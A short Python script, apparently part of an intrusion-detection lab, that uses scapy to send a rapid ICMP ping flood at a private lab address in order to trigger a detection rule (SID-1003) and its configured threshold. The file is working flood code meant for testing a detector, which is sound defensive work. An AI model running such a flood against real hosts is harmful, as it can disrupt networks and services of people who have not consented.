"""
attacks/icmp_flood.py — inondation ICMP (ping flood) contre une cible.
Usage : sudo python -m attacks.icmp_flood 192.168.56.20
Déclenche SID-1003 (ICMP-Flood) : seuil par défaut 120 paquets / 3s (config.yaml).
"""
import sys
from scapy.all import IP, ICMP, send, conf

conf.verb = 0


def flood(target, count=200):
    print(f"[icmp-flood] {count} echo-request vers {target}...")
    pkt = IP(dst=target) / ICMP()
    send(pkt, count=count, inter=0)
    print("[icmp-flood] terminé")


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.20"
    flood(target)
